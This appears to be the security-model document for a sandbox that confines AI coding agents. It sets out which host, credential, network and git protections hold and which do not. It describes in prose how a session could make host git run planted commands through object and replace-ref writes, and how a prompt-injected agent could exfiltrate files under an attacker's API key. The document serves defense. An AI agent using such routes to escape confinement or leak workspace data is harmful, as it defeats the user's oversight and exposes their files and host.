# Security model

This document analyzes the boundary that the [README's opening diagram](README.md) shows. The other
documents explain its components. The launcher source in `src/main/scala/` defines the mounts and
flags that implement the boundary:

- `AgentSandboxLauncher.scala` coordinates the lifecycle;
- the files beside it implement the individual mechanisms.

The guarantees describe the default launch options unless a passage says otherwise. Workspace rules
and opt-in features can change the session's authority, meaning what the session is allowed to do.
The sections below describe the limits and costs of each.

## Defended

**Compromise the host.**

- The host exposes the workspace and the agent-state volume, and to a launch from a linked worktree
  the main worktree's gitdir, read-only. The host does not expose the user's home or other
  workspaces.
- The containers run rootless, and agents run as an unprivileged user with `no-new-privileges`.
  - Every podman action refuses a rootful podman, except `--stats`, `--reset`, `--reset-all` and
    `--reset-run-on-host`, which only read or remove. A rootful podman makes the agent's uid and
    the container's root the host's own.
  - The session's entrypoint refuses to start unless `/proc/self/status` shows a seccomp filter,
    `no-new-privileges` and exactly the effective capabilities that `--nesting` grants. The host's
    `containers.conf` can turn the filter off, and `podman info` reports only kernel support.
  - The status check shows that a filter is loaded, not which filter. Under `--nesting=none` the
    entrypoint also runs `unshare -U`, which the launcher's profile refuses and podman's default
    profile allows ("No containers inside the sandbox by default").
- The session's writes to `$HOME` and `/tmp` outside the persistent volume are discarded when the
  session ends. So are its writes to the `project/target` of each sbt build that the launch hid
  from the host behind a volume; the launch warns about each build that it found and could not hide
  ([limitations.md](doc/limitations.md#sbt-in-a-build-made-during-a-session)).
- The launcher mounts no host container-runtime socket. Access to such a socket would let a session
  control containers outside its confinement. `SessionBoundaryTest` checks both the Docker and the
  Podman socket paths.

**Credential theft.**

- The launcher does not automatically mount host forge-token stores, cloud credential files, SSH
  private keys or the SSH agent's socket. The sandbox supports work on private repositories
  without forwarding host Git credentials.
- Agents' own provider logins are kept in the persistent volume. Some of those logins grant
  authority beyond model access, including repository or cloud access. "The web reached through the
  model provider" describes those exceptions.
  - A login that the egress proxy brokers, which is Claude Code's, Codex's or OpenCode's with
    ChatGPT, keeps its real access and refresh tokens in the volume's `store`, out of the sandbox's
    view. The sandbox holds placeholders, which work only through this volume's proxies, at the
    catalog's hosts. "Who holds a brokered value" has the limits, such as the real ID token that
    OpenCode's login receives.
  - The proxy accepts such a login only for an account that the user allowed, except in an
    `--accept-any-login` session. That session mounts no workspace, and the user confirms the
    account afterwards ("Exfiltration through allowed network traffic").
  - A launch with `--egress-login <login>:no-broker` lets that login's client write real tokens
    into the volume, where every later session on it reads them until the client replaces them.
- The guarantee covers automatic forwarding only:
  - A credential placed in the workspace is accessible like any other workspace file.
  - A credential forwarded with `--env` is available in the sandbox's environment. Egress rules
    limit where the credential can be sent, not its authority at an allowed destination
    ("Exfiltration through allowed network traffic", below). Any process in the session can use the
    credential with the authority its issuer granted.
  - A workspace cannot supply launch arguments. The launcher refuses an
    [options file](doc/options-file.md) inside the workspace.
  - Only a launch argument can specify `--env`. A workspace file cannot choose which host
    variables the sandbox receives. The launcher refuses `KO_AGENT_SANDBOX_*` names, which describe
    the launcher's enforcement settings, and prints every forwarded name.
  - The launcher passes a value from the host's environment to the sandbox container by name. Podman
    copies the value of a value-less `--env` from the launcher's process:
    - the value is in no podman argument, and not in the create command that podman records for the
      container;
    - `podman inspect` shows the value in the container's environment, as it shows every variable;
    - an explicit `--env <name>=<value>` puts the value in podman's arguments and in the recorded
      create command, including when supplied by the options file.
  - `--env-aws-cred` forwards the three values that the AWS CLI resolves on the host, and the
    profile's region if it has one, in the same way. The launcher sets each value by name in the
    create command's own environment, passes it in no podman argument, and prints the names with the
    time left (`AwsCredential.scala`).
- A credential brokered with `--egress-cred=<name>@<host>` or `--egress-preset-cred=<name>@<preset>`
  reaches neither the sandbox nor a run-on-host command; both see `<name>` set to a placeholder. The
  proxy puts the value in requests to `<host>`, or to the hosts of the catalog's entry, where the
  value keeps its issuer's authority ("Who holds a brokered value", below).

**Workspace data reaching a destination nobody chose.**

- Outbound HTTPS traffic passes through the proxy, which enforces the resolved egress rules and
  records protocol and policy decisions ("Egress proxy", below).
- The default profile starts from the inspected catalog and the presets that the launch selects:
  the agent's own and those that `--egress-preset` names. A preset is a named set of default
  rules in the proxy image. The workspace's rule file can remove or extend those grants.

**Writing to remote hosts**, subject to the resolved egress rules.

- The defaults allow bodyless reads, `POST`, `PUT`, `PATCH` and `DELETE` on the inspected model
  hosts, writes at the login hosts of the selected presets, and inspected requests for reading, Git
  fetch (`clone` and `pull`), and GitHub device login. The `anthropic` preset also allows `POST` at
  Anthropic's documentation search, `platform.claude.com/docs/mcp`. The files under the proxy's
  `defaults/preset/` list each write.
- An inspected request is refused unless its operation is granted at its path.
- The defaults refuse `git push`. A workspace can grant `git push` through `method=POST` or an
  opaque tunnel.

"Reading without being able to write", below, explains the rules, their costs and their limits.

**Being used to attack someone else.**

- The egress rules limit the reachable targets and operations. The rules do not establish that an
  allowed request is harmless.
- In every profile, the proxy refuses other ports and private addresses, including cloud metadata
  services such as 169.254.169.254. The proxy validates every resolved address at connection time.

**A session reaching another workspace, or persisting outside declared state.**

- Agent state is a per-workspace volume, and it deliberately affects later sessions of that
  workspace ("What the persistent volume holds", below). The rest of the sandbox home is discarded
  on exit.
- The networks and proxy are per run and removed with it, so concurrent sessions cannot reach one
  another through those networks and no network object is reused.

**Claude Code running commands from user or project hooks, status lines and file suggestions.**

- Claude Code's user and project hooks are blocked (the sandbox Containerfile's
  `allowManagedHooksOnly` note has the reasoning and exceptions).
- A plugin that the launch names with `--claude-plugin-dir` runs as a managed plugin, including its
  hooks and mod. The plugin's code runs inside Claude Code without a tool call, with the same access
  as the session's own commands
  ([claude-code.md](doc/agent/claude-code.md#plugins-and-mods)).
  - The host user names the plugin on the launch command line, like a `--env` forward. A workspace
    file cannot name a plugin.
  - The plugin directory is mounted read-only. The launcher refuses the directory when it contains
    or is inside the workspace or a directory that `--run-on-host` commands write, or when a
    symlink, a hard-linked file, a junction or a pipe lies under it.
  - So a session can neither add a managed plugin nor change one: not through the workspace, not
    through a host command, and not through a second name of a plugin file. A plugin that a session
    installs itself loads with its hooks and mod inert.
- `allowManagedHooksOnly` also restricts `statusLine`, `subagentStatusLine` and `fileSuggestion`
  to managed settings. So refreshing a display or suggesting a file cannot run a command from user
  or project settings.
- The image's [status-line command](doc/agent/claude-code.md#status-line) lets the host
  user customize the display through a template that the launch sets as an environment variable.
  The command substitutes field values without executing the template or evaluating the inserted
  values. That section defines the command's input and output limits.

**A workspace loosening its own confinement.**

- Claude Code's managed settings are stored in the read-only image and take precedence over
  repository settings. An organization's remote managed settings can supersede the image's settings
  (the sandbox Containerfile's managed-settings note explains the consequences).
- The rules in `.ko-agent-sandbox/egress` and `.ko-agent-sandbox/file` are read on the host
  before the container starts.
- The session's workspace mode keeps a session from writing the configuration that governs the next
  launch:
  - Under `--workspace=read-only` the whole tree is read-only.
  - Under the FUSE backend, `.ko-agent-sandbox` is protected. The name cannot be created at any
    depth, under the same name-matching rules as `.git`, and nothing under an existing
    `.ko-agent-sandbox` can be written. "The host's git executing what the sandbox wrote" states the
    exception for a concurrent host change.
  - Under `--workspace=live,bpf` the BPF backend enforces the same rules, with one difference: an
    empty directory of the name can be made and removed, but no file can be put in that directory at
    any depth (`doc/bpf-lsm-cgroup.md`, "Directories").

**The host's git executing what the sandbox wrote.** Host `git` runs what `.git` configures: hooks,
and the commands that `.git/config` names, such as `core.hooksPath`, `core.fsmonitor`, filters and
the pager.

- Under `--workspace=live,fuse` the FUSE backend prevents a session from injecting commands into
  the user's next host `git` run, within the limits that this section and "The workspace" give.
- Under `--workspace=live,bpf`, the default, the BPF backend of `doc/bpf-lsm-cgroup.md` enforces the
  same rules on the workspace directory itself, with two exceptions:
  - An empty directory may be made at a `.git` name, and that directory never gets a `HEAD`
    (`doc/bpf-lsm-cgroup.md`, "Directories").
  - A hard link that the host makes to a guarded file is ordinary data, unless the launch recorded
    the file's identity. A launch records the workspace root's `.git` and `.ko-agent-sandbox`, the
    gitdir of each submodule that the guard finds, and that submodule's `.git` pointer file when the
    gitdir's `core.worktree` leads to it (`ko-agent-fs/bpf/doc/architecture.md`, "The policy").
- An auditor finds what to trust for the BPF backend under "The BPF backend", below.

What the FUSE backend does:

- The FUSE backend refuses a new entry named `.git` at any depth, under any spelling that a
  case-insensitive host filesystem treats as that name. The BPF backend refuses such an entry that
  is not a directory, and a directory that the backend allows there never gets a `HEAD`.
- By default, the FUSE backend refuses every change in a `.git`, at any depth. The agent's git reads
  the repository, and you commit on the host.
- With `git-write` among the `--workspace` values, the FUSE backend prevents changes only to the
  protected Git entries of every repository rooted at a `.git` entry. Operational state is writable,
  so the agent's git can commit, except in a submodule (below).

  **With `git-write`, a session can make git on your host run its commands, also after the session
  ends. Use it only if you trust what runs in the session.** The launch shows the value in red.

  The protected entries under `git-write`:
  - `config` and `hooks/`;
  - files that redirect Git to another directory;
  - rebase instructions;
  - `rr-cache`, whose existence enables rerere in host merges;
  - `modules/`, which holds the Git directories of submodules;
  - `objects/info/alternates`, whose paths host git opens;
  - every other entry that the workspace policy does not list as operational
    (`ko-agent-fs/policy/src/policy.rs`, `classify_within_gitdir`).

  The bisect state is operational. A host git older than 2.34 evaluates `BISECT_NAMES` as shell
  code, and the launcher warns when the host's git is that old.
- Outside a `.git`, the FUSE backend refuses to make or write a file or symlink named `HEAD`, since
  git takes a directory for a repository only if it holds one (`ko-agent-fs/doc/git.md`, "What git
  accepts as a gitdir"). A `writable` line in `.ko-agent-sandbox/file/rule` lifts this for a
  directory (`doc/file-rules.md`, "A file named `HEAD`").
- The FUSE backend serves the tree live. A repository created on the host mid-session appears at
  once, with the same Git entries protected against modification.
- The FUSE backend treats a second name of a host-created `.git` or `.ko-agent-sandbox` in the same
  directory as that entry.
  - An NTFS 8.3 short name (`GIT~1`, `KO-AGE~1`) or a hard link is the same object on the host
    filesystem. The FUSE backend compares objects where spellings cannot be listed.
  - Neither backend recognizes a hard link that the host made from the worktree to a file inside
    `.git` or `.ko-agent-sandbox`, such as `.git/config`. A session's write through that link
    changes the protected file (`ko-agent-fs/policy/doc/git-metadata.md`, "Operations that make
    these mutations").
  - Some other cases stay uncovered (`ko-agent-fs/policy/doc/security-research.md`, "Windows 8.3
    short names").

One open exception affects these claims: the host changes the workspace while a session mutates
it.

- Linux offers `rename`, `unlink` and `rmdir` by name only. So the FUSE backend decides about a name
  and then performs the operation on that name. A second name of a guarded entry can take an
  ordinary name's place between the two steps; the operation then moves, replaces or removes the
  guarded entry as it would have the ordinary one.
- A guarded entry moved to an ordinary name is an ordinary entry there. The entry's Git
  configuration and hooks, or its egress rules, are writable under the new name.
- This exception affects the claims above, including the protection of repositories created
  mid-session and of `.ko-agent-sandbox` (`ko-agent-fs/policy/doc/security-research.md`, "Windows
  8.3 short names"). `ko-agent-fs/fuse/doc/TODO.md` keeps the exception open.

With `git-write`, the session writes `.git/objects/` and `.git/refs/`, which `git commit` needs.
That is how it can make the host's git run a command:

- It can store other contents under the hash of a file in a commit that the host has not checked
  out.
- It can have a ref in `.git/refs/replace/` name another object for that file.

A later `git pull` on the host then writes the session's contents. That includes a hook kept in the
worktree, which git runs, and a file that the file rules make read-only. `git fsck` does not report
the second route. If a session with `git-write` may have been malicious, make a fresh clone, and
bring over only the local changes that you have reviewed. The two routes may not be the only ones.

A session cannot commit or fetch in a submodule, even with `git-write`: everything below
`.git/modules/` stays read-only. A host git older than 2.54 takes a directory in there for the Git
directory of another submodule, with the configuration that a session put into it, when it fetches
submodules. A commit and a fetch both write where a session could make such a directory
(`ko-agent-fs/policy/doc/git-metadata.md`, "A submodule is read-only with `git-write` too").

Every path through which host git reaches these entries must also be protected. The launch-time
guard checks the repository that host git discovers from the workspace root, in the root or above
it, and the repositories below the root that the launch finds. For the root's repository, the guard
refuses what it cannot read or decide (`ko-agent-fs/fuse/doc/troubleshooting.md`, "The launch
refuses to start").

The guard also refuses these layouts, the last four whether or not the root has a repository:

- a symlink as the workspace root's `.git`;
- a repository at the workspace root that keeps its gitdir, or part of it such as `config`,
  at an ordinary path in the workspace, as `git init --separate-git-dir` can. The FUSE backend
  protects Git entries under a `.git` name, so the session could write that path;
- a workspace root with a valid `HEAD`, such as a bare repository, as `git init --bare` makes it.
  Its `config` and `hooks/` have ordinary names, so the session could write them, and it could make
  the directories that a root with only the `HEAD` lacks. A `.git` beside the `HEAD` makes no
  difference, since git passes over a `.git` directory that it cannot use;
- with `git-write`, in a gitdir inside the workspace, a symlink at `objects`, `objects/info` or
  either alternates file below it that leads back into the workspace. Through that link the session
  would write `alternates` under another name;
- a `core.hooksPath` or `init.templateDir` that names the workspace root itself. No read-only
  directory short of the whole tree could hold its hooks, such as `<workspace>/pre-commit`;
- a hook directory, template directory or configuration file whose path leaves a missing workspace
  directory through `..`. A session could make that directory, and git would then follow the path;
- on Linux, a mount that shows the workspace again below itself, or a hook directory, template
  directory or configuration file reached through a directory that mounts show at several paths of
  the workspace. What is read-only at one path would be writable at another;
- through a podman machine, a chain to any of these, hooks included, that leaves the directories the
  machine shares. The FUSE backend cannot see what the host follows outside them:
  - on macOS the podman machine shares `/Users`, `/private` and `/var/folders`;
  - on Windows the podman machine shares the workspace's own drive, so a link to another drive is
    refused.

These entries are served read-only instead of refused:

- hooks kept in the worktree, such as husky's `.husky/_`, a `core.hooksPath` of `githooks`, or a
  symlinked `.git/hooks`, even where the workspace is a subdirectory of the repository. The
  components that the hooks' chain passes through are immovable: the session cannot rename them ("A
  host program executing a workspace file on an event", below);
- the workspace entry that a symlink at `objects`, `objects/info` or an alternates file leads to
  from a gitdir that the session cannot write. Such a link that leads out of the workspace, to
  objects kept on another disk, is served as it is.

A file in the workspace that a command in a Git configuration names is read-only too, such as that
of a hook that the configuration defines (`hook.<name>.command`, git 2.54 and later), a filter,
`textconv`, a merge driver or `core.fsmonitor`. So is one that a variable of your shell names, such
as `GIT_EDITOR`.

- The launcher reads two forms of a command: a path, as in `./tools/clean.sh`, and an interpreter
  with a script, as in `node scripts/driver.js`. The interpreter counts too, if it is in the
  workspace.
- Where such a program is a symlink out of the workspace, as the `python` of a virtual environment
  is, the symlink itself is read-only. Make that virtual environment again on the host.
- People write commands in many ways, and these two forms do not cover them all. A `read-only` line
  is the sure way to protect a script.
- What a command runs in any other way stays writable: what `npm run lint`, `deno task lint` or
  `python -m tools.lint` runs, what a protected script itself runs, and a file below
  `node_modules/`.
  - A missing script whose name has no `/` and no `.`, such as `build` in `sh build`, stays writable
    too: a session can make it.
  - A `read-only tools/clean.sh` line in `.ko-agent-sandbox/file/rule` protects a file outside
    `node_modules` (`doc/file-rules.md`, "The rule file").
- The script of an alias stays writable, since you start it yourself.
- A program in the directory that `GIT_EXEC_PATH` names stays writable, and so does a file of data
  that a setting names, such as `gpg.ssh.allowedSignersFile`, whose keys git trusts.
- The launcher does not read a variable that makes git use another repository or object store, such
  as `GIT_DIR` or `GIT_OBJECT_DIRECTORY`.

`ko-agent-fs/policy/doc/git-metadata.md`, "Every way to a hook, a configuration file or a program",
lists what is protected and what is not.

The guard also makes the hooks that the other repositories above the root keep in the workspace
read-only, whatever repository the root has. The host's user runs git in those too, such as in a
submodule's superproject. A session can also make host git pass over a `.git/` in the root: under
the BPF backend by removing an empty `refs/`, and with `git-write` by deleting `HEAD`.

- The launch is refused where such a repository keeps its hooks in the workspace root itself, as
  when the workspace is a submodule that the superproject's `core.hooksPath` names.
- Above the repository that git uses from the root, the guard may be unable to read a repository or
  to tell where its hooks are, as when its `.git` leads to a disk that the podman machine does not
  share (`ko-agent-fs/policy/doc/git-metadata.md`, "Relocated hook directories").
  - The launcher sees what the host sees, and reports the paths of that repository that lead into
    the workspace. The guard protects them, and refuses the launch where it cannot.
  - On a host without git, the launcher reports no path that a configuration sets. If the guard
    cannot read such a repository either, its hooks can stay writable. One `include` in its
    configuration file is enough: the guard then ignores every `core.hooksPath` in that file. The
    launch prints the warning for a host without git.

The launcher asks the host's git where each repository in, above and below the root keeps its hooks
(`src/main/scala/HostGitConfig.scala`):

- An included file or the user's own Git configuration can hold `core.hooksPath`. The launcher reads
  the file of every `includeIf`, whether or not the condition holds.
- A hook directory in the workspace that the user's configuration names by an absolute path is
  read-only even when the workspace contains no repository. Git can run those hooks in others.
- A configuration file that git reads, or would read, is read-only where its path leads into the
  workspace, even if it does not exist yet: a file that an `include` names, and a `~/.gitconfig`
  that links into the workspace.
- What a symlink in a gitdir leads to in the workspace is read-only, whatever the name of the link.
  The search leaves out the directories that hold only references, logs, objects or another
  program's data (`ko-agent-fs/policy/doc/git-metadata.md`, "Relocated hook directories").
- A template directory in the workspace is read-only, with what its links lead to. The user's
  `init.templateDir` or `GIT_TEMPLATE_DIR` names it. `git clone` and `git init` copy its hooks and
  its `config` into each repository that they make, and `git clone` runs the copied `post-checkout`.
  The launcher reads that `config` as it reads an included file.
- The launcher asks only about the repositories in, above and below the root. If a repository
  elsewhere on the host names a hook directory in the workspace in its own configuration, that
  directory can stay writable, and git runs the hooks in it.
  - A `read-only <directory>` line in `.ko-agent-sandbox/file/rule` protects the directory.
- Where git cannot read the configuration of one of these repositories, the launch is refused, with
  git's message for each.
- Where the host has no git that runs on `PATH`, the launch prints a warning, if there is a
  repository or the user has a Git configuration. The guard then reads only the repository's own
  configuration, and no `init.templateDir` there. So hooks that another file names, the other files
  themselves and template directories can stay writable.
- The launcher asks the git on its own `PATH`. An editor's own git can read another system
  configuration.
- The launcher asks git once, before the start prompt. If the user sets `core.hooksPath` on the host
  after that, the session can write the directory that it names, and git runs the hooks in it.
  - The next launch protects the directory under the BPF backend, and the next launch that makes a
    new mount does under the FUSE backend.
  - The file rules keep `.githooks/`, the usual name, read-only from the start.

The launch also searches the workspace for repositories below the root, and the guard protects each:

- A nested repository's hooks that lie in a worktree are read-only, as the root's are. So is a
  gitdir with an ordinary name that its `.git` leads to. The launch refuses a nested repository
  whose configuration the guard cannot read, with the same messages as for the root's.
- A bare repository, such as those that Swift's package manager keeps in `.build/repositories/`, is
  read-only as a whole. So is a directory that holds a valid `HEAD` and nothing else of a
  repository.
- A `writable` line that covers a bare repository's `HEAD` leaves the whole repository writable.

A repository whose gitdir is outside the workspace can pass the guard if its configuration
and hooks are also unreachable through writable workspace paths:

- submodules;
- linked worktrees;
- separate gitdirs;
- `.git` files naming an external directory by its absolute path;
- launches from a subdirectory of a repository.

Git cannot work in those sessions, because the container has the workspace root and nothing above
or beside it. The launcher and the agent instructions report this limitation as a warning. A
session that only edits files can still be useful, without exposing the host's Git configuration or
hooks.

A launch from a linked worktree is the exception:

- The launch mounts the main worktree's gitdir read-only, at the path that the worktree's
  `.git` names, as the container spells it.
  - On Windows, `git worktree add` writes that path as `C:/...`. The container's `.git` is then a
    read-only pointer file the launcher writes, naming the `/mnt/<drive>/...` spelling, and the
    host's git keeps reading its own pointer.
  - Where the container could not read or follow that directory, as without a container-readable
    label on an SELinux-enforcing host, the launch mounts nothing there and warns.
- Git there reads the repository (`status`, `log`, `diff`), and every write to that directory fails.
  `git clean` and a plain `git apply` write only the working tree, so they run where the workspace
  is writable.
- The session reads that directory's configuration and hooks as a launch from the main worktree
  does, and can change nothing in that directory. `git-write` does not change this, and the launch
  says so: launch from the main worktree for a session that commits.
- Git does not work in a worktree made with `git worktree add --relative-paths`, because the image's
  git refuses the extension that option sets (`doc/TODO.md`, "a linked worktree made with
  `--relative-paths`").

These are the default protections. "Not defended" qualifies them:

- On some platforms the FUSE backend has no measured evidence ("The FUSE backend, on the platforms
  where it is unverified").
- Under `--run-on-host`, host commands write directly to the host tree without passing through the
  FUSE backend. The Seatbelt profile's deny rules protect those Git entries on that path ("Run
  on host", below).

**A host program executing a workspace file on an event, not when you build or run it.**
Some host programs run commands that the workspace's files name, on an event:

- an agent's hooks and MCP servers, when you start the agent;
- a hook manager's configuration, when you commit;
- an editor's tasks, when you open the folder;
- mise's hooks, when you enter the directory;
- a Dev Container's `initializeCommand`, when you reopen the Dev Container.

A session cannot change the files that the launcher's defaults or the workspace's rule file make
read-only, except through your own git, as a planted object does ("The host's git executing what the
sandbox wrote"). `doc/file-rules.md` has the list and the rule file. It also names the files left
writable because their program asks again after a change, such as `.codex/hooks.json` and `.envrc`.

- The FUSE backend keeps the entries that the defaults and `.ko-agent-sandbox/file/rule` name
  read-only at any depth, under the same name-matching rules as `.git`. The FUSE backend refuses to
  create such an entry by any means.
- A directory that such a name passes through cannot be renamed or replaced, and can be removed only
  when it is empty. So the name cannot be staged elsewhere and moved into place.
- Below a directory that a `writable` line names, such as `node_modules` in the defaults, a session
  can write names that the other lines protect. So the FUSE backend refuses:
  - moving a directory or symlink out of the writable directory, including renaming the writable
    directory itself;
  - a hard link of a symlink out of the writable directory;
  - a symlink into the writable directory from outside.
- The FUSE backend refuses the same moves out of a gitdir's operational state, where a listed name
  is not protected. The FUSE backend also refuses any new symlink whose target names a `.git` entry
  or spells an NTFS 8.3 short name such as `GIT~1`, whatever that name holds when the link is made.
  - The check reads the target's names when the link is made. So a symlink that the session did not
    make, into a gitdir or through a short name, still lets a later link reach that
    directory. Such a symlink is the host's, or was made before the session.
- The launch-time guard protects what a rule about names cannot express. The guard reads the tree as
  the tree is at the launch, a snapshot like the Git check above:
  - A hook directory kept in the worktree is read-only. So is the target of a symlink inside a
    listed entry at the workspace root, also when that entry links to a directory outside the
    workspace. The directories and links that each such chain passes through cannot be renamed or
    replaced.
  - A symlink at the workspace root can make a directory part of a listed name, as
    `.claude -> shared/claude` does for `shared/claude`. Below that directory the guard protects
    what that name's lines protect, including entries that the session creates later.
  - The guard refuses a listed entry, or a symlink inside one, that leads to the workspace root or
    to a directory holding the root. No read-only path could express that case.
- Under `--run-on-host` the Seatbelt profile denies writing the same files, in the same order. The
  profile cannot refuse moving a directory out of `node_modules`. So a host command can bring a
  listed name to a subdirectory that had none ("Run on host", below).

A session can still change what the selected command then runs. Review the command's diff first, as
"The workspace" says. The open cases:

- a workspace script that a task, a hook or `initializeCommand` runs;
- a `package.json` script;
- a file that an `.envrc` loads through `source_env`;
- code that a listed plugin imports from a dependency directory;
- a tool that a hook runs from `node_modules`, which the defaults leave writable. Examples are a
  husky hook running `npx lint-staged` or `npm test`, and the `lefthook` binary that lefthook's Git
  hooks run from `node_modules`. For such a workspace the read-only hook configuration fixes which
  command a commit runs, not that command's code.
  - Protecting a hook runner's own configuration, such as `.lintstagedrc` or
    `commitlint.config.*`, would add nothing while the runner's code is writable. So the defaults do
    not list that configuration.
  - Making the whole of `node_modules` read-only would stop `npm install` in the session.
- an editor extension that evaluates a workspace file on open or save;
- a dependency directory that you open in an editor or enter, as `npm explore` does;
- the target of a symlink at or inside a listed entry deeper than the workspace root's entries.

**Silent changes to what you own.** The launcher never silently modifies configuration or files it
does not own. Unannounced changes to host configuration or metadata can invalidate the user's
understanding of what the sandbox can access. These cases need a host change or an explicit notice:

- a native Linux **host** is never even prompted for sudo. Where a step needs root, the launcher
  only hands you the command.
- the podman **machine** is started when stopped, but never created, resized or upgraded: sizing and
  OS updates are yours.
- during **session setup**, a live launch makes one change in the workspace, without a notice: it
  creates each sbt build's missing `project` and `project/target` directories, empty, so that podman
  can mount a volume there
  ([limitations.md](doc/limitations.md#sbt-in-a-build-made-during-a-session)). Nothing else in the
  workspace tree changes:
  - The BPF backend judges what enters `.git` and `.ko-agent-sandbox`, and the FUSE backend denies
    creating them by name. So neither name needs a mount target in the workspace.
  - The policy's proof fixture lies under the launcher's state root.
  - `--workspace=read-only` makes the entire tree read-only.
- **`--self-test`** writes to its own scratch directory in the workspace
  ([testing.md](ko-agent-fs/doc/testing.md)).
- the **workspace's SELinux labels** are never changed. On an enforcing host a container reads an
  plain bind mount only under `:Z`, which relabels the directory recursively. No launch passes
  `:Z` for the workspace, only for the launcher's own files:
  - The FUSE backend's mountpoint needs no relabel.
  - A permissive or disabled host reads the workspace unrelabeled.
  - On an enforcing host, `--workspace=read-only` refuses rather than relabels, unless the tree
    already has a shared container-accessible context. Such a context is a container type with no
    MCS categories, since categories from a previous `:Z` are private to the container they were
    assigned to.

The launcher owns what it writes:

- its images, containers, networks and named volumes;
- its state root, which holds each workspace's state, and the cache root of `--run-on-host`;
- its install directory `~/.local/share/ko-agent-sandbox`.

The launcher owns podman objects by name. `--reset-all` removes the containers, networks and
volumes whose names match the generated patterns, the containers by force:

- `ko-agent-sandbox-*` and `ko-agent-egress-*` names that end in the twelve-hex path hash and, for
  per-run resources, in the eight-hex run suffix;
- the self-test probe container `ko-agent-self-test-share-` followed by only that suffix.

`--build` also replaces a container named `ko-agent-fs-extract` or `ko-agent-bpf-extract`.

Those patterns are reserved. An object created by hand under such a name is removed like the
launcher's own objects. The launcher refuses a launch whose `--persistent-volume` matches the
volumes' pattern.

**Accidentally exposing an over-broad workspace.** Before creating any resource, the launcher
refuses:

- filesystem roots, including Windows drive and UNC roots;
- the current user's configured homes (`HOME` on POSIX; `USERPROFILE` and `HOME` on Windows), the
  Windows shared profile `PUBLIC`, and every ancestor of those directories.
  - The macOS data-volume spelling (`/System/Volumes/Data/...`) counts as the same directory.
    `toRealPath` does not collapse that firmlink alias.
- the well-known home containers, whether or not a configured home lies beneath them: `/home`,
  `/Users` and the Windows profiles root (`%SystemDrive%\Users`, or `C:\Users` when `SystemDrive`
  is unset).
  - The direct children of those containers are refused too: another account's home exposes that
    account exactly as this account's home would.
  - POSIX root's own homes, `/root` and `/var/root`, are refused too.
- a path whose current or ancestor directory has a dot-prefixed name;
- the container user's home, `/home/nonroot`, and anything beneath it. The workspace root is
  mounted at its own path, where the workspace would sit among the session's home, the persistent
  volume and the agents' state.
- a path at which the sandbox image has an entry (`/tmp`, `/usr/local/bin`), or a path beneath a
  directory of the image that the sandbox user cannot enter (`/root`). `/tmp/app` binds into `/tmp`
  and is accepted.
  - The launcher checks by running the image. So a directory that a later image adds is refused
    without a list to update.
  - An `absent` answer is cached per image Id, and a rebuilt image has a new Id.
- on Windows, a UNC path, in every workspace mode. The mount path is the one that WSL gives a drive,
  `/mnt/<drive>/...`, and a share has no such path.

A workspace *inside* a home is accepted: `~/src/app` and `~/app` are both valid choices. Refusing
them would leave nowhere obvious to work.

The launcher reports every problem in finding a home:

- a `HOME` that is set but invalid fails the launch on POSIX;
- on Windows an invalid secondary value (Git Bash's POSIX-style `HOME`) is dropped with a warning
  when another home variable resolved;
- a home that cannot be resolved to a real path is refused by its exact spelling, with a warning;
- with no home variable set at all (cron, CI, `env -i`), the launch proceeds under the built-in
  refusals above and says so.

This check is an accident guard, not a complete path boundary. The launcher does not enumerate the
system's accounts or prove that the chosen directory is a project. So selecting some other broad
directory still exposes that directory in full. The security boundary begins at the exact workspace
root that the user selects.

## Not defended

**Prompt injection.** The sandbox does not detect or prevent an agent from following malicious
instructions. The sandbox limits the actions available to the compromised agent. Claude Code's auto
mode ([claude-code.md](doc/agent/claude-code.md)) screens actions with a classifier. This document
counts auto mode as no defense.

**Exfiltration through allowed network traffic.**

- A model host allows writes wherever its API offers them, inspected or not. `api.anthropic.com`
  receives the conversation by design.
- At a host where the rules allow writes and that the session does not credential-lock, the proxy
  does not refuse a credential that is not the session's, so a process can write to an account that
  is not the user's. Each session locks the API hosts of the logins that it brokers,
  `api.anthropic.com`, `chatgpt.com` and `api.openai.com`, and the hosts of the preset credentials
  that it selects.
  - An injected instruction can supply the attacker's own API key. Any process in the session can
    then send workspace files under that key, to whatever the provider's API stores for the key's
    owner to retrieve later.
  - Reported demonstrations exist against Anthropic's Files API
    (https://embracethered.com/blog/posts/2025/claude-abusing-network-access-and-anthropic-api-for-data-exfiltration/)
    and against Cowork (https://www.promptarmor.com/resources/claude-cowork-exfiltrates-files).
  - `--egress=deny-unless-selected` does not help: the model host is the receiving host.
  - Another provider's API is a receiving host only when the launch selects that provider's preset
    or the workspace's rule file allows it. A launch uses only the agent's own provider's preset
    unless `--egress-preset` names more. A file's `allow preset` line for a preset that the launch
    did not select is reported as a widening at every launch.
  - On an inspected model host, each such upload is a line with its method and path, and with the
    fields that "The audit line grammar" defines. A tunnel logs one `CONNECT` per connection.
  - Under `--egress-login <login>:no-broker`, the proxy does not lock that login's API host, unless
    a selected preset credential or another brokered login uses the host.
  - No launch option makes the proxy refuse a foreign credential at a host that is in neither the
    preset credential catalog nor the login catalog. The hosts among them where the rules can allow
    writes are the write hosts of the `google` and `aws` presets, and each host outside both
    catalogs that a workspace rule opens to writes. Nor does an option lock `platform.claude.com`,
    which the login catalog names only for its token endpoints.
  - Copilot's four model hosts refuse a foreign credential only when the launch selects
    `COPILOT_GITHUB_TOKEN@github`: the proxy does not broker Copilot's login, so no launch can
    allow only the user's account.
  - `--egress-preset-cred` supplies the session's own credential. At the entry's
    credential-locked hosts, the proxy then refuses a request that carries any other credential,
    and a write that carries none outside the routes that the catalog lists
    (`doc/egress-proxy.md`, "Preset credentials").
    - The proxy looks for a credential in the forms that the catalog declares for the host. A form
      that the service accepts and the catalog lacks reopens the attack (`doc/design.md`, "Refusing
      another credential at a credential-locked host").
    - At an entry's host where the rules grant only reads, the proxy forwards a foreign key. That
      rests on an assumption that the proxy does not check: a read stores nothing that the key's
      owner retrieves later.
  - At the API hosts of the brokered logins where the rules grant writes, the proxy refuses any
    credential but an accepted login's and those that the launch selected, as above. It accepts a
    login only for an account that `--egress-login <login>:email=<email>` or `:user=<id>` allows
    (`doc/login-brokering.md`). The limits above on the declared forms and on reads apply.
    - `email=` accepts a login whose provider reports the allowed address as verified, or whose
      login proves control of the address, as Claude's mailed link does. It relies on that
      verification, which holds for the time that it was made (OpenID Connect Core 1.0, section
      5.1), and on the address staying with the user: an issuer "MAY re-use an email Claim Value
      across different End-Users at different points in time" (section 5.7), as OpenAI does 30
      days after a deletion. So it does not tell apart two accounts that held one address;
